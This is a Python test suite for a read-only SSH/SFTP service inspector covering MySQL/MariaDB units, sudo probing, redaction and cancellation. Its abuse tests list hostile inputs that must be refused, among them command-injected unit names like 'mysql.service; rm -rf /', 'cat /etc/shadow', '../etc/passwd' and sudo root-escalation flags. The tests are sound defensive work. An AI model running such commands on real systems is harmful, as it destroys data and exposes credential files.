    def _run_read(self, conn, host_replies, files, unit=None, sftp_enter_error=None, ssh_id=None, database_password=None):
        self.store.remote_access_save('p1', {'ssh_connection_id': ssh_id or self.ssh['id'], 'unit': unit},
                                      expect_revision=None)
        commands = []
        reads = []
        replies = list(host_replies)

        def fake_run(argv, record, secret, timeout_s, **kwargs):
            self.assertIs(kwargs.get('read_only'), True)
            galera_host._command(argv, read_only=True)
            if kwargs.get('before_login'):
                kwargs['before_login']()
            commands.append(list(argv))
            return replies.pop(0)

        with mock.patch.object(galera_host, 'run', side_effect=fake_run), \
                mock.patch.object(sftp, 'SftpSession',
                                  side_effect=lambda **kwargs: FakeSftp(
                                      files, reads, enter_error=sftp_enter_error,
                                      before_login=kwargs.get('before_login'))):
            report = remote_service.read_service(self.store, 'p1', conn, database_password=database_password)
        validate_schema(report, SCHEMA)
        return report, commands, reads

    def test_pid_source_performance_schema_hit_skips_pid_file(self):
        conn = FakeConn(
            identity=[['/var/lib/mysql/db1.pid', 'db1.internal', '1796587263', '8.0.46']],
            uptime=[['Uptime', '100']],
            main_pid=[['104']],
        )
        report, commands, reads = self._run_read(
            conn,
            [{'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}]
            + _sudo_1915_replies('mysql.service'),
            {'/etc/hostname': b'db1\n'},
        )
        self.assertEqual(report['state'], 'ready')
        self.assertEqual(report['unit'], 'mysql.service')
        self.assertEqual(report['proof']['status'], 'proved')
        self.assertEqual(report['proof']['checks'][0]['id'], 'pid')
        self.assertIs(report['proof']['checks'][0]['ok'], True)
        self.assertIn('performance_schema', report['proof']['checks'][0]['detail'])
        self.assertEqual(reads, [('/etc/hostname', 255)])
        self.assertEqual(commands[1:], [
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', 'mysql.service'],
        ])
        self.assertEqual(report['sudo']['status'], 'ok')
        self.assertNotIn('/etc/sudoers', json.dumps(report))

    def test_pid_source_performance_schema_miss_falls_back_to_pid_file(self):
        for miss in ([], [['NULL']], ConnectorError('Table performance_schema.threads does not exist')):
            with self.subTest(miss=miss):
                # Recreate store link cleanly per subtest.
                prev = self.store.remote_access_get('p1')
                if prev is not None:
                    self.store.remote_access_delete('p1', expect_revision=prev['revision'])
                conn = FakeConn(
                    identity=[['/run/mysqld/mysqld.pid', 'db1.example', '1796587263', '10.11.14-MariaDB']],
                    uptime=[['Uptime', '100']],
                    main_pid=miss,
                )
                report, commands, reads = self._run_read(
                    conn,
                    [{'exit_code': 0, 'output': MARIADB_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}]
                    + _sudo_1915_replies('mariadb.service'),
                    {'/run/mysqld/mysqld.pid': b'277\n', '/etc/hostname': b'DB1\n'},
                )
                self.assertEqual(report['state'], 'ready')
                self.assertEqual(report['unit'], 'mariadb.service')
                self.assertEqual(report['units'], [{'unit': 'mariadb.service', 'load_state': 'loaded', 'active_state': 'active'}])
                self.assertEqual(report['proof']['status'], 'proved')
                self.assertEqual(report['proof']['checks'][0]['id'], 'pid')
                self.assertIs(report['proof']['checks'][0]['ok'], True)
                self.assertIn('pid_file', report['proof']['checks'][0]['detail'])
                self.assertEqual(reads, [('/run/mysqld/mysqld.pid', 64), ('/etc/hostname', 255)])
                self.assertEqual(commands[1:], [
                    ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mariadb.service'],
                    ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', 'mariadb.service'],
                    ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', 'mariadb.service'],
                ])

    def test_pid_source_both_missing_yields_warning_with_howto_sentence(self):
        conn = FakeConn(
            identity=[['/var/lib/mysql/db1.pid', 'db1.example', '1796587263', '10.11.14-MariaDB']],
            uptime=[['Uptime', '100']],
            main_pid=[],
        )
        report, _commands, reads = self._run_read(
            conn,
            [
                {'exit_code': 0, 'output': MARIADB_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None},
                {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
            ],
            {
                '/var/lib/mysql/db1.pid': sftp.SftpError('permission denied', code=3, reason='permission'),
                '/etc/hostname': b'db1\n',
            },
        )
        self.assertEqual(report['state'], 'ready')
        self.assertEqual(report['proof']['status'], 'warning')
        self.assertIsNone(report['proof']['checks'][0]['ok'])
        self.assertEqual(report['proof']['detail'],
                         'Enable performance_schema, or add operator to the group that can read /var/lib/mysql/db1.pid.')
        self.assertEqual(report['sudo']['status'], 'denied')
        self.assertEqual(reads, [('/var/lib/mysql/db1.pid', 64), ('/etc/hostname', 255)])

    def test_timestamp_unix_unsupported_retries_once_with_text_timestamp(self):
        conn = FakeConn(
            identity=[['/run/mysqld/mysqld.pid', 'db1', '1796576500', '10.11.14-MariaDB']],
            uptime=[['Uptime', '100']],
            main_pid=[['277']],
        )
        text_show = MARIADB_BLOCK.replace('@1796587163', 'Sun 2026-12-06 17:00:00 UTC')
        report, commands, _reads = self._run_read(
            conn,
            [
                {'exit_code': 1, 'output': "systemctl: unrecognized option '--timestamp=unix'\n",
                 'truncated': False, 'outcome': 'error', 'reason': None},
                {'exit_code': 0, 'output': text_show, 'truncated': False, 'outcome': 'ok', 'reason': None},
                {'exit_code': 127, 'output': 'sh: 1: sudo: not found\n', 'truncated': False, 'outcome': 'error', 'reason': None},
            ],
            {'/etc/hostname': b'db1\n'},
            unit='mysql.service',
        )
        self.assertEqual(commands[0], [
            'systemctl', 'show', '--property=' + galera_host.SERVICE_PROPERTIES, '--timestamp=unix', '--', 'mysql.service',
        ])
        self.assertEqual(commands[1], [
            'systemctl', 'show', '--property=' + galera_host.SERVICE_PROPERTIES, '--', 'mysql.service',
        ])
        self.assertEqual(commands[2], ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mariadb.service'])
        self.assertEqual(report['unit'], 'mariadb.service')
        self.assertEqual(report['service']['started_at'], '2026-12-06T17:00:00+00:00')
        self.assertEqual(report['sudo']['status'], 'missing')

    def test_sftp_invalid_sql_pid_path_is_note_while_transport_io_is_ssh_error(self):
        conn = FakeConn(
            identity=[['../etc/passwd', 'db1', '1796587263', '8.0.46']],
            uptime=[['Uptime', '100']],
            main_pid=[],
        )
        report, _commands, reads = self._run_read(
            conn,
            [{'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}]
            + _sudo_1915_replies('mysql.service'),
            {'/etc/hostname': b'db1\n'},
        )
        self.assertEqual(report['state'], 'ready')
        self.assertEqual(reads, [('/etc/hostname', 255)])
        self.assertTrue(any('not a safe absolute SFTP path' in note for note in report['notes']))
        self.assertEqual(report['proof']['status'], 'warning')
        self.assertEqual(report['proof']['detail'],
                         'Enable performance_schema, or add operator to the group that can read the pid file.')

        prev = self.store.remote_access_get('p1')
        self.store.remote_access_delete('p1', expect_revision=prev['revision'])
        conn2 = FakeConn(
            identity=[['/run/mysqld/mysqld.pid', 'db1', '1796587263', '8.0.46']],
            uptime=[['Uptime', '100']],
            main_pid=[],
        )
        report2, _commands, _reads = self._run_read(
            conn2,
            [{'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}],
            {'/run/mysqld/mysqld.pid': sftp.SftpError('The SSH connection was lost.', reason=None)},
        )
        self.assertEqual(report2['state'], 'ssh_error')
        self.assertIn('was lost', report2['reason'])

    def test_schema_validates_all_report_states_and_rejects_revision_1_values(self):
        # no_link (with profile_id and with null profile_id)
        for pid in ('p1', None):
            report = remote_service.base_report(self.store, pid)
            self.assertEqual(report['state'], 'no_link')
            validate_schema(report, SCHEMA)

        # invalid_link
        self.store.remote_access_save('p1', {'ssh_connection_id': self.ssh['id'], 'unit': 'mysql.service'},
                                      expect_revision=None)
        self.store.save('profile', {'name': 'db1', 'host': 'changed.example', 'port': 3306, 'user': 'reader'}, 'p1')
        invalid = remote_service.base_report(self.store, 'p1')
        self.assertEqual(invalid['state'], 'invalid_link')
        validate_schema(invalid, SCHEMA)

        # Rebind for not_systemd and ssh_error and garbage/no-unit-selected ready reports.
        prev = self.store.remote_access_get('p1')
        self.store.remote_access_delete('p1', expect_revision=prev['revision'])
        conn = FakeConn(identity=[['/run/mysqld/mysqld.pid', 'db1', '1796587263', '8.0.46']],
                        uptime=[['Uptime', '100']], main_pid=[['104']])
        not_systemd, _cmds, _reads = self._run_read(
            conn,
            [{'exit_code': 127, 'output': 'systemctl: command not found\n', 'truncated': False, 'outcome': 'error', 'reason': None}],
            {},
        )
        self.assertEqual(not_systemd['state'], 'not_systemd')

        prev = self.store.remote_access_get('p1')
        self.store.remote_access_delete('p1', expect_revision=prev['revision'])
        no_unit, _cmds, _reads = self._run_read(
            conn,
            [{'exit_code': 0, 'output': 'garbage output\n', 'truncated': False, 'outcome': 'ok', 'reason': None}],
            {'/etc/hostname': b'db1\n'},
        )
        self.assertEqual(no_unit['state'], 'ready')
        self.assertIsNone(no_unit['unit'])
        self.assertIsNone(no_unit['service'])
        self.assertIsNone(no_unit['systemd'])

        # Negative schema assertions: revision 1 names and unknown fields must fail validation.
        bad_check = copy.deepcopy(no_unit)
        bad_check['proof']['checks'][0]['id'] = 'pid_file'
        with self.assertRaises(AssertionError):
            validate_schema(bad_check, SCHEMA)

        for legacy_sudo in ('password_required', 'not_allowed'):
            bad_sudo = copy.deepcopy(no_unit)
            bad_sudo['sudo']['status'] = legacy_sudo
            with self.assertRaises(AssertionError):
                validate_schema(bad_sudo, SCHEMA)

        bad_extra = copy.deepcopy(no_unit)
        bad_extra['unexpected'] = True
        with self.assertRaises(AssertionError):
            validate_schema(bad_extra, SCHEMA)

    def test_two_step_older_sudo_and_truncated_listing_is_unknown_not_ssh_error(self):
        conn = FakeConn(
            identity=[['/var/lib/mysql/db1.pid', 'db1', '1796587263', '8.0.46']],
            uptime=[['Uptime', '100']],
            main_pid=[['104']],
        )
        # 1.9.5p2 two-step ok
        _out1, out2 = SUDO_PROBES_OLD['1.9.5p2']['ops']
        step1_old = [
            {'exit_code': 0, 'output': '/usr/bin/systemctl %s mysql.service\n' % verb,
             'truncated': False, 'outcome': 'ok', 'reason': None}
            for verb in remote_service.SERVICE_VERBS
        ]
        report, commands, _reads = self._run_read(
            conn,
            [{'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}]
            + step1_old
            + [{'exit_code': 0, 'output': out2, 'truncated': False, 'outcome': 'ok', 'reason': None}],
            {'/etc/hostname': b'db1\n'},
        )
        self.assertEqual(report['state'], 'ready')
        self.assertEqual(report['sudo']['status'], 'ok')
        self.assertEqual(commands[1:4], [
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', 'mysql.service'],
        ])
        self.assertEqual(commands[4], ['sudo', '-n', '-l', '-l'])

        # Truncated step 1 or step 2 stays state='ready' with sudo.status='unknown', never ssh_error.
        for label, replies in (
                ('step1_truncated', [
                    {'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None},
                    {'exit_code': None, 'output': 'Sudoers entry:', 'truncated': True, 'outcome': 'unknown', 'reason': 'cap'},
                    {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                    {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                ]),
                ('step2_truncated', [
                    {'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None},
                ] + step1_old + [
                    {'exit_code': None, 'output': out2[:80], 'truncated': True, 'outcome': 'unknown', 'reason': 'cap'},
                ]),
        ):
            with self.subTest(case=label):
                prev = self.store.remote_access_get('p1')
                self.store.remote_access_delete('p1', expect_revision=prev['revision'])
                rep, _cmds, _rds = self._run_read(conn, replies, {'/etc/hostname': b'db1\n'})
                self.assertEqual(rep['state'], 'ready')
                self.assertEqual(rep['sudo']['status'], 'unknown')
                self.assertIn('size limit', rep['sudo']['detail'])

    def test_redaction_keeps_app_built_sudoers_line_exact_while_redacting_untrusted_text(self):
        expected_line = (
            'ops ALL=(root) NOPASSWD: /usr/bin/systemctl restart mysql.service, '
            '/usr/bin/systemctl start mysql.service, /usr/bin/systemctl stop mysql.service, '
            '/usr/bin/systemctl start --no-block mysql.service'
        )
        for secret_word in ('mysql', 'ops', 'restart'):
            with self.subTest(secret=secret_word):
                prev = self.store.remote_access_get('p1')
                if prev is not None:
                    self.store.remote_access_delete('p1', expect_revision=prev['revision'])
                ssh = ssh_connections.save(self.store, {
                    'connection': {'name': 'Secret SSH ' + secret_word, 'host': 'db1.example',
                                   'user': 'ops', 'auth': 'password'},
                    'secret': secret_word,
                })['connection']
                conn = FakeConn(
                    identity=[['/var/lib/mysql/db1.pid', 'db1', '1796587263', '8.0.46']],
                    uptime=ConnectorError('uptime error leaking ' + secret_word),
                    main_pid=[['104']],
                )
                show_with_secret = MYSQL_LAB_SHOW.replace(
                    '/usr/lib/systemd/system/mysql.service',
                    '/usr/lib/systemd/system/' + secret_word + '.service',
                )
                report, _cmds, _reads = self._run_read(
                    conn,
                    [
                        {'exit_code': 0, 'output': show_with_secret, 'truncated': False, 'outcome': 'ok', 'reason': None},
                        {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                        {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                        {'exit_code': 1, 'output': 'sudo: a password is required\n', 'truncated': False, 'outcome': 'error', 'reason': None},
                    ],
                    {'/etc/hostname': b'db1\n'},
                    ssh_id=ssh['id'],
                    database_password=secret_word,
                )
                self.assertEqual(report['sudo']['sudoers_line'], expected_line)
                self.assertEqual(
                    report['sudo']['detail'],
                    'ops cannot run systemctl restart mysql.service through sudo without a password on this host.')
                self.assertTrue(any('[redacted]' in note and secret_word not in note for note in report['notes']))
                self.assertIn('[redacted]', report['service']['fragment_path'])
                self.assertNotIn(secret_word, report['service']['fragment_path'])

                # Untrusted SSH/SFTP error text still redacts secrets.
                prev = self.store.remote_access_get('p1')
                self.store.remote_access_delete('p1', expect_revision=prev['revision'])
                err_report, _cmds2, _rds2 = self._run_read(
                    conn,
                    [{'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}],
                    {},
                    sftp_enter_error=sftp.SftpError('transport broke near ' + secret_word),
                    ssh_id=ssh['id'],
                    database_password=secret_word,
                )
                self.assertEqual(err_report['state'], 'ssh_error')
                self.assertIn('[redacted]', err_report['reason'])
                self.assertNotIn(secret_word, err_report['reason'])

    def test_all_ssh_user_reports_sudo_unknown_with_no_line_and_skips_sudo_command(self):
        ssh_all = ssh_connections.save(self.store, {'connection': {
            'name': 'ALL user', 'host': 'db1.example', 'user': 'ALL', 'auth': 'agent'}})['connection']
        conn = FakeConn(
            identity=[['/var/lib/mysql/db1.pid', 'db1', '1796587263', '8.0.46']],
            uptime=[['Uptime', '100']],
            main_pid=[['104']],
        )
        report, commands, _reads = self._run_read(
            conn,
            [{'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}],
            {'/etc/hostname': b'db1\n'},
            ssh_id=ssh_all['id'],
        )
        self.assertEqual(report['state'], 'ready')
        self.assertEqual(report['sudo']['status'], 'unknown')
        self.assertIsNone(report['sudo']['sudoers_line'])
        self.assertEqual(len(commands), 1)

    def test_cancel_stops_hanging_ssh_command_and_refuses_later_logins(self):
        self.store.remote_access_save('p1', {'ssh_connection_id': self.ssh['id'], 'unit': None}, expect_revision=None)
        conn = FakeConn(
            identity=[['/var/lib/mysql/db1.pid', 'db1', '1796587263', '8.0.46']],
            uptime=[['Uptime', '100']],
            main_pid=[['104']],
        )
        # 1. Cancel while systemctl show is waiting on the cancel event: raises CancelledRead, never ssh_error, no SFTP/sudo.
        cancel = threading.Event()
        started = threading.Event()
        sftp_called = []
        commands = []

        def hanging_run(argv, record, secret, timeout_s, **kwargs):
            commands.append(list(argv))
            event = kwargs.get('cancel')
            self.assertIs(event, cancel)
            if kwargs.get('before_login'):
                kwargs['before_login']()
            started.set()
            self.assertTrue(event.wait(_HANDSHAKE_S), 'cancel event was never signalled')
            return {'exit_code': None, 'output': '', 'truncated': False,
                    'outcome': 'unknown', 'reason': 'SSH was cancelled; it may have run.'}

        def trigger():
            if started.wait(_HANDSHAKE_S):
                cancel.set()

        thread = threading.Thread(target=trigger, daemon=True)
        thread.start()
        with mock.patch.object(galera_host, 'run', side_effect=hanging_run), \
                mock.patch.object(sftp, 'SftpSession', side_effect=lambda **kw: sftp_called.append(kw)):
            with read_cancel.scope(cancel), self.assertRaises(read_cancel.CancelledRead):
                remote_service.read_service(self.store, 'p1', conn)
        thread.join(_JOIN_S)
        self.assertFalse(thread.is_alive(), 'the cancel trigger thread did not finish')
        self.assertEqual(len(commands), 1)
        self.assertEqual(sftp_called, [])

        # 2. Cancel right after systemctl show: SFTP before_login refuses and sudo never runs.
        cancel2 = threading.Event()
        commands2 = []
        sftp_entered = []

        def show_then_cancel(argv, record, secret, timeout_s, **kwargs):
            self.assertIs(kwargs.get('cancel'), cancel2)
            commands2.append(list(argv))
            cancel2.set()
            return {'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}

        with mock.patch.object(galera_host, 'run', side_effect=show_then_cancel), \
                mock.patch.object(sftp, 'SftpSession', side_effect=lambda **kw: sftp_entered.append(kw)):
            with read_cancel.scope(cancel2), self.assertRaises(read_cancel.CancelledRead):
                remote_service.read_service(self.store, 'p1', conn)
        self.assertEqual(len(commands2), 1)
        self.assertEqual(sftp_entered, [])

        # 3. Cancel while inside SFTP before_login (when SftpSession invokes its guard).
        cancel3 = threading.Event()
        reads3 = []

        def run_ok_show(argv, record, secret, timeout_s, **kwargs):
            return {'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}

        class CancellingSftp(FakeSftp):
            def __enter__(self):
                cancel3.set()
                return super().__enter__()

        with mock.patch.object(galera_host, 'run', side_effect=run_ok_show), \
                mock.patch.object(sftp, 'SftpSession',
                                  side_effect=lambda **kw: CancellingSftp(
                                      {'/etc/hostname': b'db1\n'}, reads3, before_login=kw.get('before_login'))):
            with read_cancel.scope(cancel3), self.assertRaises(read_cancel.CancelledRead):
                remote_service.read_service(self.store, 'p1', conn)
        self.assertEqual(reads3, [])

        # 4. Cancel during step 2 of older sudo (waits on cancel event): raises CancelledRead, never ssh_error.
        cancel4 = threading.Event()
        started4 = threading.Event()
        commands4 = []

        def run_step2_hangs(argv, record, secret, timeout_s, **kwargs):
            self.assertIs(kwargs.get('cancel'), cancel4)
            commands4.append(list(argv))
            if argv[0] == 'systemctl':
                return {'exit_code': 0, 'output': MYSQL_LAB_SHOW, 'truncated': False, 'outcome': 'ok', 'reason': None}
            if len(argv) == 8:
                return {'exit_code': 0, 'output': '/usr/bin/systemctl %s mysql.service\n' % argv[6],
                        'truncated': False, 'outcome': 'ok', 'reason': None}
            started4.set()
            self.assertTrue(kwargs['cancel'].wait(_HANDSHAKE_S))
            return {'exit_code': None, 'output': '', 'truncated': False,
                    'outcome': 'unknown', 'reason': 'SSH was cancelled; it may have run.'}

        thread4 = threading.Thread(target=lambda: started4.wait(_HANDSHAKE_S) and cancel4.set(), daemon=True)
        thread4.start()
        with mock.patch.object(galera_host, 'run', side_effect=run_step2_hangs), \
                mock.patch.object(sftp, 'SftpSession',
                                  side_effect=lambda **kw: FakeSftp(
                                      {'/etc/hostname': b'db1\n'}, [], before_login=kw.get('before_login'))):
            with read_cancel.scope(cancel4), self.assertRaises(read_cancel.CancelledRead):
                remote_service.read_service(self.store, 'p1', conn)
        thread4.join(_JOIN_S)
        self.assertFalse(thread4.is_alive(), 'the cancel trigger thread did not finish')
        self.assertEqual(commands4[-1], ['sudo', '-n', '-l', '-l'])


class ReadOnlyRunnerAbuseTests(unittest.TestCase):
    def setUp(self):
        self.ssh_record = {
            'id': 'a' * 32, 'name': 'Host', 'host': 'db1.example', 'port': 22,
            'user': 'operator', 'auth': 'agent', '_known_hosts': '/tmp/known_hosts',
        }

    def test_valid_read_only_shapes_are_accepted(self):
        props = '--property=' + galera_host.SERVICE_PROPERTIES
        valid = (
            ['systemctl', 'show', props, '--timestamp=unix', '--', 'mysql.service'],
            ['systemctl', 'show', props, '--', 'mysql@main.service'],
            ['systemctl', 'show', props, '--timestamp=unix', '--', *galera_host.SERVICE_CANDIDATES],
            ['systemctl', 'show', props, '--', *galera_host.SERVICE_CANDIDATES],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', 'mysql@tenant.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', 'mysql@bootstrap.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', 'mysql@bootstrap.service'],
            ['sudo', '-n', '-l', '-l', '--', 'galera_new_cluster'],
            ['sudo', '-n', '-l', '-l'],
        )
        for argv in valid:
            with self.subTest(argv=argv):
                self.assertEqual(galera_host._command(argv, read_only=True), ' '.join(argv))

    def test_abuse_cases_are_refused_before_ssh_is_resolved(self):
        props = '--property=' + galera_host.SERVICE_PROPERTIES
        bad_units = (
            'mysql.service;id',
            'mysql.service; rm -rf /',
            'mysql service.service',
            'mysql.service --now',
            '-mysql.service',
            '-H',
            '--now',
            r'mysql\x2d1.service',
            'a' * 201 + '.service',
        )
        abuses = [
            # Outside the read shapes (including phase-2 write commands and removed single -l).
            ['systemctl', 'restart', 'mysql.service'],
            ['systemctl', 'stop', 'mysql.service'],
            ['systemctl', 'start', 'mysql.service'],
            ['systemctl', 'list-units', '--type=service'],
            ['sudo', '-n', '--', 'systemctl', 'restart', 'mysql.service'],
            ['sudo', '-n', '-l', '--', 'systemctl', 'restart', 'mysql.service'],
            ['sudo', '-n', '-l'],
            ['sudo', '-n', '-ll', '--', 'systemctl', 'restart', 'mysql.service'],
            ['sudo', '-n', '-ll'],
            ['sudo', '-n', '-l', '-l', '-U', 'root'],
            ['sudo', '-n', '-U', 'root', '-l', '-l'],
            ['sudo', '-n', '-l', '-l', '-u', 'root'],
            ['sudo', '-n', '-u', 'root', '-l', '-l'],
            ['sudo', '-n', '-l', '-l', '-h', 'db1.example'],
            ['sudo', '-n', '-h', 'db1.example', '-l', '-l'],
            ['sudo', '-S', '-l', '-l'],
            ['sudo', '-n', '-S', '-l', '-l'],
            ['sudo', '-A', '-l', '-l'],
            ['sudo', '-n', '-A', '-l', '-l'],
            ['sudo', '-k', '-l', '-l'],
            ['sudo', '-n', '-k'],
            ['sudo', '-K', '-l', '-l'],
            ['sudo', '-n', '-K'],
            ['sudo', '-v'],
            ['sudo', '-n', '-v'],
            ['sudo', '-n', '-l', '-l', '--'],
            ['sudo', '-n', '-l', '-l', 'extra'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mysql.service', 'extra'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'status', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', 'galera_new_cluster', 'extra'],
            ['sudo', '-n', '-l', '-l', '--', '/usr/bin/galera_new_cluster'],
            ['sudo', '-n', '-l', '-l', '--', '/usr/bin/systemctl', 'restart', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', '/bin/systemctl', 'restart', 'mysql.service'],
            ['systemctl', 'show', '--property=Id', '--', 'mysql.service'],
            ['systemctl', 'show', props, '--timestamp=us', '--', 'mysql.service'],
            ['systemctl', 'show', props, 'mysql.service'],
            ['systemctl', 'show', props, '--'],
            ['mysqld', '--version'],
            ['cat', '/etc/shadow'],
            # More than one saved unit (and reordered candidates).
            ['systemctl', 'show', props, '--timestamp=unix', '--', 'mysql.service', 'mariadb.service'],
            ['systemctl', 'show', props, '--', 'a.service', 'b.service', 'c.service'],
            ['systemctl', 'show', props, '--', 'mariadb.service', 'mysql.service', 'mysqld.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mysql.service', 'mariadb.service'],
            # restart -- <unit>, start --no-block -- <unit>, bootstrap unit and option variants must never be accepted.
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', '--', 'mysql.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', 'mysql@bootstrap.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', '--', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', 'mysql@bootstrap.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'stop', '--no-block', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', '--no-block', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', '--no-block', 'start', 'mariadb.service'],
            ['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', 'mariadb.service', 'extra'],
            ['sudo', '-n', '-l', '-l', '--', '/usr/bin/systemctl', 'start', '--no-block', 'mariadb.service'],
            ['systemctl', 'restart', '--', 'mysql.service'],
            ['sudo', '-n', '--', 'systemctl', 'restart', '--', 'mysql.service'],
        ]
        for unit in bad_units:
            abuses.append(['systemctl', 'show', props, '--timestamp=unix', '--', unit])
            abuses.append(['sudo', '-n', '-l', '-l', '--', 'systemctl', 'restart', unit])
            abuses.append(['sudo', '-n', '-l', '-l', '--', 'systemctl', 'start', '--no-block', unit])

        with mock.patch.object(sftp, 'find_ssh') as find_ssh, \
                mock.patch.object(sftp, 'ssh_options') as ssh_options, \
                mock.patch.object(subprocess, 'Popen') as popen:
            for argv in abuses:
                with self.subTest(argv=argv), self.assertRaises(ValueError):
                    galera_host.run(argv, self.ssh_record, None, 20, cap=65536,
                                    host_key_alias='db1.example', read_only=True)
            find_ssh.assert_not_called()
            ssh_options.assert_not_called()
            popen.assert_not_called()


if __name__ == '__main__':
    unittest.main()
